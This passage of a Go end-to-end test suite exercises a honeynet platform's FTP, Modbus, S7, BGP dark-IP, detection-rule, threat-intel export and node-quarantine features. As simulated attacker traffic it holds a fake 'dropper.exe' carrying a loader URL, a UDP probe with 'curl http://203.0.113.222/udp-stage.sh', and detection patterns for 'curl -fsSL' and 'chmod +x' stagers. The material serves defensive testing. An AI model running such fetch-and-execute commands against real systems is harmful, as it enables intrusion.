		_ = probeResp.Body.Close()
		if string(probeBody) == "404 page not found\n" || probeResp.Header.Get("X-Content-Type-Options") == "nosniff" || string(probeBody) == bodyStr {
			t.Fatalf("%s non-auth probe fingerprint failed: status=%d body=%q", tc.code, probeResp.StatusCode, string(probeBody))
		}

		webEv := e2eWaitPotEvent(t, wEvents, "web.request")
		ja3FP, ok := webEv.Payload["client_fp"].(map[string]any)
		if !ok || ja3FP["kind"] != "ja3" || len(ja3FP["hash"].(string)) != 32 {
			t.Fatalf("%s HTTPS web.request missing passive JA3 client_fp: %+v", tc.code, webEv.Payload["client_fp"])
		}
		if tc.code == "gitlab" {
			observedJA3 = ja3FP["hash"].(string)
			gitlabEvID := e2eIngestLiveEvent(t, api, honeypotNode.ID, gitlabPotID, attackerIPv4, webEv)
			_, glDoc := doAuthedJSON(t, router, adminToken, http.MethodGet, "/api/v1/events/"+gitlabEvID, nil)
			glAttr, ok := glDoc["data"].(map[string]any)["canary_attribution"].(map[string]any)
			if !ok || glAttr["breadcrumb_id"] != kubeBCID {
				t.Fatalf("expected kube_token Bearer header to trigger canary-pivot for %s, got %+v", kubeBCID, glDoc["data"])
			}
		}
	}

	// Verify Causal Graph shows all 4 triggered Canary breadcrumbs!
	gCode, gDoc := doAuthedJSON(t, router, adminToken, http.MethodGet, "/api/v1/canary/graph?only_triggered=1", nil)
	if gCode != http.StatusOK || int(gDoc["data"].(map[string]any)["summary"].(map[string]any)["triggered_breadcrumbs"].(float64)) != 4 {
		t.Fatalf("expected 4 triggered breadcrumbs in causal graph, got status=%d doc=%+v", gCode, gDoc)
	}

	// =========================================================================
	// PHASE 3: FTP In-Memory STOR Capture, Modbus 0x2B & S7 0x07 SZL CoW Services
	// =========================================================================
	// 3A. FTP EPSV + STOR in-memory PE upload
	ftpPort := e2eFreeTCPPort(t)
	ftpPot := createPotRecord("ftp", ftpPort)
	ftpEvents := make(chan protocol.Event, 16)
	ftpSvc, err := pots.New("ftp")
	if err != nil {
		t.Fatal(err)
	}
	if err := ftpSvc.Start(context.Background(), protocol.PotTarget{
		ID: ftpPot.ID, Service: "ftp", Port: ftpPort, Config: map[string]any{"bind": "127.0.0.1"},
	}, func(ev protocol.Event) { ftpEvents <- ev }); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = ftpSvc.Stop() })

	ftpCtrl, err := net.DialTimeout("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(ftpPort)), 2*time.Second)
	if err != nil {
		t.Fatal(err)
	}
	defer ftpCtrl.Close()
	_ = ftpCtrl.SetDeadline(time.Now().Add(5 * time.Second))
	ftpReader := bufio.NewReader(ftpCtrl)
	_, _ = ftpReader.ReadString('\n') // 220
	ftpCmd := func(cmd string) string {
		_, _ = io.WriteString(ftpCtrl, cmd+"\r\n")
		line, err := ftpReader.ReadString('\n')
		if err != nil {
			t.Fatalf("FTP %s failed: %v", cmd, err)
		}
		return line
	}
	_ = ftpCmd("USER ops")
	_ = ftpCmd("PASS ops123")
	epsvResp := ftpCmd("EPSV")
	epsvMatch := regexp.MustCompile(`\(\|\|\|(\d+)\|\)`).FindStringSubmatch(epsvResp)
	if len(epsvMatch) != 2 {
		t.Fatalf("unexpected EPSV response: %q", epsvResp)
	}
	epsvDataPort, _ := strconv.Atoi(epsvMatch[1])
	ftpData, err := net.DialTimeout("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(epsvDataPort)), 2*time.Second)
	if err != nil {
		t.Fatal(err)
	}
	if r150 := ftpCmd("STOR dropper.exe"); !strings.HasPrefix(r150, "150 ") {
		t.Fatalf("FTP STOR 150 = %q", r150)
	}
	ftpPE := append([]byte{0x4D, 0x5A, 0x90, 0x00, 0x50, 0x45, 0x00, 0x00}, []byte("http://203.0.113.210:9000/loader.exe")...)
	ftpPESum := sha256.Sum256(ftpPE)
	wantFTPPESHA := hex.EncodeToString(ftpPESum[:])
	_, _ = ftpData.Write(ftpPE)
	_ = ftpData.Close()
	_, _ = ftpReader.ReadString('\n') // 226

	liveFTPUploadEv := e2eWaitPotEvent(t, ftpEvents, "ftp.upload")
	if liveFTPUploadEv.Payload["sha256"] != wantFTPPESHA || liveFTPUploadEv.Payload["magic"] != "PE/MZ" {
		t.Fatalf("unexpected ftp.upload event: %+v", liveFTPUploadEv.Payload)
	}
	_ = e2eIngestLiveEvent(t, api, honeypotNode.ID, ftpPot.ID, attackerIPv4, liveFTPUploadEv)

	// 3B. Modbus Function 0x2B / MEI 0x0E Read Device Identification
	modbusPort := e2eFreeTCPPort(t)
	modbusPot := createPotRecord("modbus", modbusPort)
	modbusEvents := make(chan protocol.Event, 16)
	modbusSvc, err := pots.New("modbus")
	if err != nil {
		t.Fatal(err)
	}
	if err := modbusSvc.Start(context.Background(), protocol.PotTarget{
		ID: modbusPot.ID, Service: "modbus", Port: modbusPort, Config: map[string]any{"bind": "127.0.0.1"},
	}, func(ev protocol.Event) { modbusEvents <- ev }); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = modbusSvc.Stop() })

	mbConn, err := net.DialTimeout("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(modbusPort)), 2*time.Second)
	if err != nil {
		t.Fatal(err)
	}
	defer mbConn.Close()
	_ = mbConn.SetDeadline(time.Now().Add(5 * time.Second))
	// MBAP (tx=1, proto=0, len=5, unit=1) + PDU (0x2B, 0x0E, 0x01, 0x00)
	if _, err := mbConn.Write([]byte{0x00, 0x01, 0x00, 0x00, 0x00, 0x05, 0x01, 0x2b, 0x0e, 0x01, 0x00}); err != nil {
		t.Fatal(err)
	}
	var mbHdr [7]byte
	if _, err := io.ReadFull(mbConn, mbHdr[:]); err != nil {
		t.Fatal(err)
	}
	mbPDU := make([]byte, int(binary.BigEndian.Uint16(mbHdr[4:6]))-1)
	if _, err := io.ReadFull(mbConn, mbPDU); err != nil {
		t.Fatal(err)
	}
	validModbusVendors := [][]byte{
		[]byte("Schneider Electric"),
		[]byte("ABB"),
		[]byte("WAGO"),
		[]byte("Phoenix Contact"),
	}
	modbusMatched := false
	for _, vendor := range validModbusVendors {
		if bytes.Contains(mbPDU, vendor) {
			modbusMatched = true
			break
		}
	}
	if mbPDU[0] != 0x2b || !modbusMatched {
		t.Fatalf("unexpected Modbus 0x2B response: %x (%q)", mbPDU, string(mbPDU))
	}
	liveModbusEv := e2eWaitPotEvent(t, modbusEvents, "modbus.device_id")
	_ = e2eIngestLiveEvent(t, api, honeypotNode.ID, modbusPot.ID, attackerIPv4, liveModbusEv)

	// 3C. S7comm ROSCTR=0x07 USERDATA SZL 0x0011 Read
	s7Port := e2eFreeTCPPort(t)
	s7Pot := createPotRecord("s7comm", s7Port)
	s7Events := make(chan protocol.Event, 16)
	s7Svc, err := pots.New("s7comm")
	if err != nil {
		t.Fatal(err)
	}
	if err := s7Svc.Start(context.Background(), protocol.PotTarget{
		ID: s7Pot.ID, Service: "s7comm", Port: s7Port, Config: map[string]any{"bind": "127.0.0.1"},
	}, func(ev protocol.Event) { s7Events <- ev }); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = s7Svc.Stop() })

	s7Conn, err := net.DialTimeout("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(s7Port)), 2*time.Second)
	if err != nil {
		t.Fatal(err)
	}
	defer s7Conn.Close()
	_ = s7Conn.SetDeadline(time.Now().Add(5 * time.Second))
	sendTPKT := func(body []byte) []byte {
		frame := append([]byte{0x03, 0x00, byte((len(body) + 4) >> 8), byte(len(body) + 4)}, body...)
		if _, err := s7Conn.Write(frame); err != nil {
			t.Fatal(err)
		}
		var th [4]byte
		if _, err := io.ReadFull(s7Conn, th[:]); err != nil {
			t.Fatal(err)
		}
		out := make([]byte, int(binary.BigEndian.Uint16(th[2:4]))-4)
		if _, err := io.ReadFull(s7Conn, out); err != nil {
			t.Fatal(err)
		}
		return out
	}
	_ = sendTPKT([]byte{0x11, 0xe0, 0, 0, 0, 1, 0, 0xc0, 1, 0x0a, 0xc1, 2, 0x01, 0x00, 0xc2, 2, 0x01, 0x02})
	szlResp := sendTPKT([]byte{
		0x02, 0xf0, 0x80,
		0x32, 0x07, 0x00, 0x00, 0x00, 0x01, 0x00, 0x08, 0x00, 0x08,
		0x00, 0x01, 0x12, 0x04, 0x11, 0x44, 0x01, 0x00,
		0xff, 0x09, 0x00, 0x04, 0x00, 0x11, 0x00, 0x01,
	})
	validS7Orders := [][]byte{
		[]byte("6ES7 315-2EH14-0AB0"),
		[]byte("6ES7 317-2EK14-0AB0"),
		[]byte("6ES7 314-6EH04-0AB0"),
		[]byte("6ES7 412-2EK07-0AB0"),
	}
	s7Matched := false
	for _, order := range validS7Orders {
		if bytes.Contains(szlResp, order) {
			s7Matched = true
			break
		}
	}
	if !s7Matched {
		t.Fatalf("unexpected S7 SZL 0x0011 response: %x", szlResp)
	}
	liveS7Ev := e2eWaitPotEvent(t, s7Events, "s7.szl")
	_ = e2eIngestLiveEvent(t, api, honeypotNode.ID, s7Pot.ID, attackerIPv4, liveS7Ev)

	// =========================================================================
	// PHASE 4: BGP (ebgp_multihop_ttl, md5_password fail-closed, IPv6 /128 MP-BGP),
	// Live UDP Dark-IP Catch-All, Boolean/Hex Detection Rules,
	// Fail-Closed EDL & STIX 2.1 Exports, and Node Quarantine
	// =========================================================================
	md5LoopBGP := startTestBGPPeerServerWithMD5(t, 64512, "e2e-bgp-md5-secret")
	loopBGP := startTestBGPPeerServerWithMD5(t, 64512, "")

	// Create IPv4 /32 and IPv6 /128 active Dark-IP leases in prodDomain.
	for _, spec := range []map[string]any{
		{
			"network_domain_id": prodDomain.ID,
			"dark_ips":          []string{"192.0.2.200"},
			"target_node_id":    honeypotNode.ID,
			"mode":              protocol.DarkIPModeL3Sinkhole,
			"catch_all_ports":   true,
		},
		{
			"network_domain_id": prodDomain.ID,
			"dark_ips":          []string{"2001:db8:42::200"},
			"target_node_id":    honeypotNode.ID,
			"next_hop_ip":       "2001:db8:42::40",
			"mode":              protocol.DarkIPModeL3Sinkhole,
		},
	} {
		lCode, lResp := doAuthedJSON(t, router, adminToken, http.MethodPost, "/api/v1/steering/dark-ip/leases", spec)
		if lCode != http.StatusCreated {
			t.Fatalf("create Dark-IP lease failed: status=%d resp=%v", lCode, lResp)
		}
		lID := lResp["data"].(map[string]any)["id"].(string)
		if err := api.db.Model(&store.DarkIPLease{}).Where("id = ?", lID).Updates(map[string]any{
			"status": "active", "node_sync_status": "synced", "device_receipt_status": "applied",
		}).Error; err != nil {
			t.Fatal(err)
		}
	}

	md5Code, md5Resp := doAuthedJSON(t, router, adminToken, http.MethodPost, "/api/v1/steering/bgp/peers", map[string]any{
		"name":                   "e2e-mpbgp-md5-rr",
		"network_domain_id":      prodDomain.ID,
		"enabled":                true,
		"peer_ip":                "127.0.0.1",
		"peer_port":              md5LoopBGP.port(),
		"peer_asn":               64512,
		"local_asn":              64513,
		"router_id":              "192.0.2.11",
		"next_hop_mode":          "node_ip",
		"hold_time_seconds":      30,
		"keepalive_seconds":      5,
		"ebgp_multihop_ttl":      4,
		"md5_password":           "e2e-bgp-md5-secret",
		"auto_announce_dark_ips": false,
	})
	if md5Code != http.StatusCreated {
		t.Fatalf("create MD5 BGP peer failed: status=%d resp=%v", md5Code, md5Resp)
	}
	md5View := md5Resp["data"].(map[string]any)
	md5PeerID := md5View["id"].(string)
	if md5View["md5_password"] != "********" || md5View["has_md5_password"] != true || int(md5View["ebgp_multihop_ttl"].(float64)) != 4 {
		t.Fatalf("unexpected MD5 BGP peer presentation: %+v", md5View)
	}
	if runtime.GOOS == "linux" && md5LoopBGP.md5Enforced {
		md5Deadline := time.Now().Add(5 * time.Second)
		for time.Now().Before(md5Deadline) {
			if st, ok := api.bgp.Status(md5PeerID); ok && st.SessionState == steeringbgp.StateEstablished {
				break
			}
			time.Sleep(20 * time.Millisecond)
		}
		if st, ok := api.bgp.Status(md5PeerID); !ok || st.SessionState != steeringbgp.StateEstablished || !st.MD5Enforced {
			t.Fatalf("expected Linux kernel TCP_MD5SIG E2E peer to establish, got %+v", st)
		}
	} else {
		md5Deadline := time.Now().Add(3 * time.Second)
		for time.Now().Before(md5Deadline) {
			if st, ok := api.bgp.Status(md5PeerID); ok && st.SessionState == steeringbgp.StateError {
				break
			}
			time.Sleep(20 * time.Millisecond)
		}
		st, ok := api.bgp.Status(md5PeerID)
		if !ok || st.SessionState != steeringbgp.StateError || st.MD5Enforced || !strings.Contains(st.MD5UnsupportedReason, "TCP_MD5SIG") || !strings.Contains(st.LastError, steeringbgp.ErrMD5Unavailable.Error()) {
			t.Fatalf("expected fail-closed MD5 StateError without TCP_MD5SIG, got ok=%v st=%+v", ok, st)
		}
		if got := md5LoopBGP.accepted.Load(); got != 0 {
			t.Fatalf("plaintext BGP connection leaked to MD5 peer listener: accepted=%d, want 0", got)
		}
	}
	delMD5Code, _ := doAuthedJSON(t, router, adminToken, http.MethodDelete, "/api/v1/steering/bgp/peers/"+md5PeerID+"?revision=1", nil)
	if delMD5Code != http.StatusOK {
		t.Fatalf("delete MD5 BGP peer failed: status=%d", delMD5Code)
	}

	pCode, pResp := doAuthedJSON(t, router, adminToken, http.MethodPost, "/api/v1/steering/bgp/peers", map[string]any{
		"name":                   "e2e-mpbgp-rr",
		"network_domain_id":      prodDomain.ID,
		"enabled":                true,
		"peer_ip":                "127.0.0.1",
		"peer_port":              loopBGP.port(),
		"peer_asn":               64512,
		"local_asn":              64513,
		"router_id":              "192.0.2.10",
		"next_hop_mode":          "node_ip",
		"hold_time_seconds":      30,
		"keepalive_seconds":      5,
		"ebgp_multihop_ttl":      4,
		"communities":            []string{"65000:666"},
		"auto_announce_dark_ips": true,
	})
	if pCode != http.StatusCreated {
		t.Fatalf("create BGP peer failed: status=%d resp=%v", pCode, pResp)
	}
	peerView := pResp["data"].(map[string]any)
	peerID := peerView["id"].(string)
	if int(peerView["ebgp_multihop_ttl"].(float64)) != 4 {
		t.Fatalf("unexpected BGP peer presentation: %+v", peerView)
	}

	wantBGPPrefixes := []string{"192.0.2.200/32", "2001:db8:42::200/128"}
	bgpDeadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(bgpDeadline) {
		if slices.Equal(loopBGP.prefixes(), wantBGPPrefixes) {
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	if !slices.Equal(loopBGP.prefixes(), wantBGPPrefixes) {
		t.Fatalf("MP-BGP dual-stack routes = %v, want %v", loopBGP.prefixes(), wantBGPPrefixes)
	}
	if hopLimit, hErr := api.bgp.ActiveSocketHopLimit(peerID); hErr == nil && hopLimit != 4 {
		t.Fatalf("expected live BGP dialer IP_TTL=4, got %d", hopLimit)
	}

	// Live UDP Dark-IP Catch-All Probe Attribution -> darkip_catchall_probe (protocol: "udp")!
	darkEvents := make(chan protocol.Event, 8)
	darkMgr, err := darkip.NewWithBackend(t.TempDir(), honeypotNode.ID, e2eDarkIPBackend{}, func(ev protocol.Event) {
		darkEvents <- ev
	}, nil)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(darkMgr.Shutdown)

	darkReceipt := darkMgr.ApplyWithCatchAll(context.Background(), protocol.DarkIPApply{
		NodeID:   honeypotNode.ID,
		Revision: 1,
		Leases: []protocol.DarkIPTarget{{
			LeaseID:   "e2e-dark-lease-v4",
			DomainID:  prodDomain.ID,
			IP:        "192.0.2.200",
			PrefixLen: 32,
			Mode:      protocol.DarkIPModeL3Sinkhole,
		}},
	}, "ref-e2e-dark", darkip.CatchAllConfig{
		Enabled:          true,
		Banner:           "220 No UDP Reflection\r\n",
		BindAddress:      "127.0.0.1",
		FallbackPorts:    []int{0},
		UDPFallbackPorts: []int{0},
		ReadTimeout:      300 * time.Millisecond,
		MaxProbeBytes:    2048,
	})
	if !darkReceipt.Success || len(darkMgr.CatchAllBoundUDPPorts()) != 1 {
		t.Fatalf("Dark-IP catch-all setup failed: receipt=%+v ports=%v", darkReceipt, darkMgr.CatchAllBoundUDPPorts())
	}
	udpConn, err := net.DialTimeout("udp", net.JoinHostPort("127.0.0.1", strconv.Itoa(darkMgr.CatchAllBoundUDPPorts()[0])), time.Second)
	if err != nil {
		t.Fatal(err)
	}
	defer udpConn.Close()
	udpProbe := append([]byte("SNMP-EXPLOIT curl http://203.0.113.222/udp-stage.sh "), bytes.Repeat([]byte("Z"), 2400)...)
	if _, err := udpConn.Write(udpProbe); err != nil {
		t.Fatal(err)
	}
	liveUDPDarkEv := e2eWaitPotEvent(t, darkEvents, darkip.DarkIPCatchAllEvent)
	if liveUDPDarkEv.Payload["protocol"] != "udp" || liveUDPDarkEv.Payload["banner_sent"] != false || liveUDPDarkEv.Payload["probe_bytes"] != 2048 {
		t.Fatalf("unexpected UDP catch-all event payload: %+v", liveUDPDarkEv.Payload)
	}
	const attackerIPv6 = "2001:db8:dead::beef"
	_ = e2eIngestLiveEvent(t, api, honeypotNode.ID, "", attackerIPv6, liveUDPDarkEv)

	// YARA-Style Boolean Condition + Hex-Wildcard Detection Rule with MITRE ATT&CK / Engage Metadata!
	ruleCode, ruleResp := doAuthedJSON(t, router, adminToken, http.MethodPost, "/api/v1/detection-rules", map[string]any{
		"key":               "custom:e2e-pe-or-stager",
		"name":              "E2E Boolean & Hex Wildcard PE Dropper",
		"severity":          "critical",
		"condition":         "$method and ($pe_hdr or 2 of ($stage*))",
		"mitre_techniques":  []string{"T1190", "T1059.004"},
		"engage_activities": []string{"EAC0005", "EAC0011"},
		"patterns": []map[string]any{
			{"id": "method", "field": "method", "operator": "contains", "value": "POST"},
			{"id": "pe_hdr", "field": "body", "operator": "hex", "value": "4D 5A ?? ?? 50 45 00 00"},
			{"id": "stage1", "field": "body", "operator": "contains", "value": "curl -fsSL"},
			{"id": "stage2", "field": "body", "operator": "contains", "value": "chmod +x"},
		},
	})
	if ruleCode != http.StatusCreated {
		t.Fatalf("create boolean/hex detection rule failed: status=%d resp=%v", ruleCode, ruleResp)
	}

	const attackerRuleIP = "198.51.100.66"
	ruleHitEvID := uuid.NewString()
	rawPEBody := base64.StdEncoding.EncodeToString([]byte{0x4D, 0x5A, 0xeb, 0x02, 0x50, 0x45, 0x00, 0x00, 0x64, 0x86})
	ingCode, ingResp := ingestRequest(t, api, honeypotNode.ID, map[string]any{
		"event_id":   ruleHitEvID,
		"service":    "http",
		"event_type": "web.request",
		"ts":         time.Now().Unix(),
		"src":        map[string]any{"ip": attackerRuleIP, "port": 52300},
		"dst":        map[string]any{"ip": "192.0.2.40", "port": 8080},
		"payload": map[string]any{
			"method": "POST",
			"path":   "/upload.jsp",
			"body":   rawPEBody,
		},
		"tags": []string{"http"},
	})
	if ingCode != http.StatusOK {
		t.Fatalf("ingest rule-matching event failed: status=%d resp=%v", ingCode, ingResp)
	}
	var detectedRow store.AttackEvent
	if err := api.db.First(&detectedRow, "event_id = ?", ruleHitEvID).Error; err != nil {
		t.Fatal(err)
	}
	var storedHits []detection.Hit
	if err := json.Unmarshal(detectedRow.Detections, &storedHits); err != nil || len(storedHits) != 1 {
		t.Fatalf("expected boolean+hex detection rule hit on ingest, got %s (%v)", detectedRow.Detections, err)
	}
	if !slices.Equal(storedHits[0].MITRETechniques, []string{"T1190", "T1059.004"}) || !slices.Equal(storedHits[0].EngageActivities, []string{"EAC0005", "EAC0011"}) {
		t.Fatalf("missing MITRE/Engage metadata on stored detection hit: %+v", storedHits[0])
	}

	// Simulate accidental/forged canary-pivot events from Protected-IPs, KnownActiveAddrs, Node IPs, BGP Router/Peer IPs, Dark-IP leases, and loopback!
	protectedLeakCandidates := []string{
		"10.20.1.45",        // prodDomain protected_addrs CIDR
		"::ffff:10.20.1.45", // IPv4-mapped IPv6 bypass attempt
		"2001:db8:cafe::99", // prodDomain IPv6 protected_addrs CIDR
		"198.51.100.99",     // prodDomain protected_addrs single IP
		"198.51.100.77",     // prodDomain known_active_addrs
		"198.51.100.88",     // prodDomain relay_meta nat_egress_ips
		"192.0.2.11",        // patientZeroNode IP
		"192.0.2.40",        // honeypotNode IP
		"192.0.2.10",        // BGP router_id
		"192.0.2.200",       // Active Dark-IP sinkhole lease
		"127.0.0.1",         // Loopback
	}
	for _, protectedSrc := range protectedLeakCandidates {
		ingestRequest(t, api, honeypotNode.ID, map[string]any{
			"event_id":   uuid.NewString(),
			"service":    "ssh",
			"event_type": "ssh.credential",
			"ts":         time.Now().Unix(),
			"src":        map[string]any{"ip": protectedSrc, "port": 41000},
			"dst":        map[string]any{"ip": "192.0.2.40", "port": 22},
			"payload": map[string]any{
				"auth_attempt": map[string]any{"protocol": "ssh", "username": "deploy", "ssh_key_fp": sshRecordedFP},
			},
			"tags": []string{"ssh"},
		})
	}

	// Verify Firewall EDL & OASIS STIX 2.1 Exports enforce Fail-Closed Protected-IP Exclusion!
	edlReq := httptest.NewRequest(http.MethodGet, "/api/v1/intel/export/edl?hours=24", nil)
	edlReq.Header.Set("Authorization", "Bearer "+viewerToken)
	edlRec := httptest.NewRecorder()
	router.ServeHTTP(edlRec, edlReq)
	if edlRec.Code != http.StatusOK {
		t.Fatalf("EDL export failed: %d %s", edlRec.Code, edlRec.Body.String())
	}
	edlLines := strings.Fields(edlRec.Body.String())
	wantEDL := []string{attackerIPv4, attackerRuleIP, attackerIPv6}
	if !slices.Equal(edlLines, wantEDL) {
		t.Fatalf("EDL lines = %v, want exact %v", edlLines, wantEDL)
	}

	stixReq := httptest.NewRequest(http.MethodGet, "/api/v1/intel/export/stix?hours=24", nil)
	stixReq.Header.Set("Authorization", "Bearer "+viewerToken)
	stixRec := httptest.NewRecorder()
	router.ServeHTTP(stixRec, stixReq)
	if stixRec.Code != http.StatusOK || !strings.HasPrefix(stixRec.Header().Get("Content-Type"), "application/stix+json") {
		t.Fatalf("STIX 2.1 export failed: %d ct=%q body=%s", stixRec.Code, stixRec.Header().Get("Content-Type"), stixRec.Body.String())
	}
	rawSTIX := stixRec.Body.String()
	for _, mustInclude := range []string{
		"Honeynet Deception Sensor",
		attackerIPv4,
		attackerRuleIP,
		attackerIPv6,
		wantSCPSHA,
		wantFTPPESHA,
		"http://203.0.113.200:8080/stage2.elf",
		"http://203.0.113.210:9000/loader.exe",
		"http://203.0.113.222/udp-stage.sh",
		observedJA3,
		observedHASSH,
		"T1190",
	} {
		if !strings.Contains(rawSTIX, mustInclude) {
			t.Fatalf("STIX 2.1 bundle missing expected indicator/metadata %q:\n%s", mustInclude, rawSTIX)
		}
	}
	for _, mustExclude := range []string{
		"10.20.1.45", "10.20.1.9", "2001:db8:cafe::99", "198.51.100.99",
		"198.51.100.77", "198.51.100.88", "192.0.2.11", "192.0.2.40",
		"192.0.2.10", "192.0.2.200", "127.0.0.1",
	} {
		if strings.Contains(rawSTIX, mustExclude) {
			t.Fatalf("CRITICAL: STIX 2.1 bundle leaked Protected/Infrastructure IP %q:\n%s", mustExclude, rawSTIX)
		}
	}

	// =========================================================================
	// PHASE 5: Compromised Patient-Zero Node Quarantine Blocks Forged Ingest & Secrets
	// =========================================================================
	hmacSecret := "e2e-waf-traction-hmac-secret-never-expose-when-quarantined"
	pzPot := store.PotInstance{
		Base: store.NewBase(), NodeID: patientZeroNode.ID, ServiceCode: "http",
		Name: "pz-web", Port: 18080, Config: datatypes.JSON(`{"bind":"0.0.0.0"}`), DesiredStatus: "running",
	}
	if err := api.db.Create(&pzPot).Error; err != nil {
		t.Fatal(err)
	}
	if err := api.db.Create(&store.TractionConnector{
		Base: store.NewBase(), Name: "e2e-openresty", DomainID: prodDomain.ID,
		Kind: "openresty", SyncMode: "pull", Enabled: true, TargetPotID: &pzPot.ID,
		TargetUpstream: "192.0.2.11:18080", TrustedProxyCIDRs: datatypes.JSON(`["192.0.2.1/32"]`),
		RequireSignature: true, Config: datatypes.JSON(`{"agent_hmac_secret":"` + hmacSecret + `"}`), Revision: 1,
	}).Error; err != nil {
		t.Fatal(err)
	}

	pzSock := &potTestSocket{}
	pzConn := &agentConnection{gateway: api.agents, nodeID: patientZeroNode.ID, conn: pzSock, handshaking: true}
	if err := api.agents.openSession(pzConn, patientZeroNode.IP); err != nil {
		t.Fatal(err)
	}

	pzSock.sent = nil
	qCode, qResp := doAuthedJSON(t, router, adminToken, http.MethodPost, "/api/v1/nodes/"+patientZeroNode.ID+"/quarantine", map[string]any{
		"reason": "Patient-Zero Canary pivot triggered from prod-app-01",
	})
	if qCode != http.StatusOK {
		t.Fatalf("quarantine Patient-Zero node failed: status=%d resp=%v", qCode, qResp)
	}
	quarantinePush, _ := json.Marshal(pzSock.sent)
	if strings.Contains(string(quarantinePush), hmacSecret) || !strings.Contains(string(quarantinePush), `"pots":[]`) {
		t.Fatalf("quarantined node socket was not stripped of active pots & traction secrets: %s", string(quarantinePush))
	}

	// Forged event upload from quarantined Patient-Zero node MUST fail with HTTP 403 NODE_QUARANTINED!
	forgedEvID := uuid.NewString()
	forgedBatch, _ := json.Marshal([]map[string]any{eventPayload(forgedEvID, time.Now().Unix())})
	forgedRec := httptest.NewRecorder()
	forgedCtx, _ := gin.CreateTestContext(forgedRec)
	forgedCtx.Request = httptest.NewRequest(http.MethodPost, "/agent/v1/events:batch", bytes.NewReader(forgedBatch))
	forgedCtx.Set("agent.node", store.Node{Base: store.Base{ID: patientZeroNode.ID}, Status: "quarantined"})
	api.ingestEvents(forgedCtx)
	if forgedRec.Code != http.StatusForbidden || !strings.Contains(forgedRec.Body.String(), "NODE_QUARANTINED") {
		t.Fatalf("expected 403 NODE_QUARANTINED for forged ingest from quarantined node, got %d %s", forgedRec.Code, forgedRec.Body.String())
	}
	var forgedStored int64
	api.db.Model(&store.AttackEvent{}).Where("event_id = ?", forgedEvID).Count(&forgedStored)
	if forgedStored != 0 {
		t.Fatalf("forged event from quarantined node was persisted!")
	}
}

func TestHoneynetHardeningCrossModuleRDPPersonaSenseAndWAFStickyRoundtrip(t *testing.T) {
	gin.SetMode(gin.TestMode)
	api, adminToken := newAuthedConsoleTestEnv(t)
	if err := api.db.AutoMigrate(&store.CoverageScope{}); err != nil {
		t.Fatal(err)
	}
	router := api.consoleRouter()

	domSlug := "sense-rdp-vlan"
	dom := store.NetworkDomain{
		Base:             store.NewBase(),
		Slug:             domSlug,
		SlugKey:          &domSlug,
		Name:             "Sense & RDP VLAN",
		Kind:             "vlan",
		CIDRs:            datatypes.JSON(`["198.51.100.0/29"]`),
		ProtectedAddrs:   datatypes.JSON(`["198.51.100.1"]`),
		KnownActiveAddrs: datatypes.JSON(`["198.51.100.2"]`),
		RelayMeta:        datatypes.JSON(`{}`),
		Revision:         1,
	}
	if err := api.db.Create(&dom).Error; err != nil {
		t.Fatal(err)
	}

	capsRaw, _ := json.Marshal([]string{
		"pot.ssh", "pot.https", "pot.http", "pot.smb", "pot.rdp", "pot.ldap",
	})
	linuxNode := store.Node{
		Base:            store.NewBase(),
		Name:            "linux-sensor-01",
		PrimaryDomainID: dom.ID,
		IP:              "198.51.100.3",
		AddressMode:     "custom",
		OS:              "linux",
		Status:          "online",
		Capabilities:    datatypes.JSON(capsRaw),
	}
	if err := api.db.Create(&linuxNode).Error; err != nil {
		t.Fatal(err)
	}

	// 1. Apply Windows Domain Persona onto a Linux kernel node -> verify KERNEL_TCP_STACK_OS_MISMATCH coherence finding.
	pApplyCode, pApplyResp := doAuthedJSON(t, router, adminToken, http.MethodPost, "/api/v1/personas/apply", map[string]any{
		"node_id":          linuxNode.ID,
		"persona_id":       protocol.PersonaWindowsDomain,
		"bind_ip":          "198.51.100.4",
		"replace_existing": true,
		"auto_start":       true,
	})
	if pApplyCode != http.StatusOK {
		t.Fatalf("personas/apply failed: %d %v", pApplyCode, pApplyResp)
	}
	cohCode, cohResp := doAuthedJSON(t, router, adminToken, http.MethodGet, "/api/v1/personas/coherence?node_id="+linuxNode.ID, nil)
	if cohCode != http.StatusOK {
		t.Fatalf("personas/coherence failed: %d %v", cohCode, cohResp)
	}
	rawCoh, _ := json.Marshal(cohResp)
	if !strings.Contains(string(rawCoh), "KERNEL_TCP_STACK_OS_MISMATCH") {
		t.Fatalf("expected KERNEL_TCP_STACK_OS_MISMATCH on Linux node hosting Windows persona: %s", string(rawCoh))
	}

	// 2. Live RDP TLS Upgrade + 9-char mstshash Canary Breadcrumb Attribution + JA3 client_fp.
	bcCode, bcResp := doAuthedJSON(t, router, adminToken, http.MethodPost, "/api/v1/canary/breadcrumbs", map[string]any{
		"name":           "Jumpbox RDP Canary",
		"token_kind":     "rdp_profile",
		"username":       "rdp_9x8y7_jumpadmin",
		"source_node_id": linuxNode.ID,
	})
	if bcCode != http.StatusCreated {
		t.Fatalf("create rdp_profile canary failed: %d %v", bcCode, bcResp)
	}
	rdpBCID := bcResp["data"].(map[string]any)["breadcrumb"].(map[string]any)["id"].(string)

	tlsProv, err := potcert.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	rdpPort := e2eFreeTCPPort(t)
	rdpEvents := make(chan protocol.Event, 16)
	rdpSvc, err := pots.New("rdp", tlsProv)
	if err != nil {
		t.Fatal(err)
	}
	if err := rdpSvc.Start(context.Background(), protocol.PotTarget{
		ID: "e2e-rdp-pot", Service: "rdp", Port: rdpPort, Config: map[string]any{"bind": "127.0.0.1"},
	}, func(ev protocol.Event) { rdpEvents <- ev }); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = rdpSvc.Stop() })

	rdpConn, err := net.DialTimeout("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(rdpPort)), 2*time.Second)
	if err != nil {
		t.Fatal(err)
	}
	defer rdpConn.Close()
	_ = rdpConn.SetDeadline(time.Now().Add(5 * time.Second))

	// Send X.224 Connection Request with 9-char truncated mstshash="rdp_9x8y7" and PROTOCOL_SSL | PROTOCOL_HYBRID (0x03).
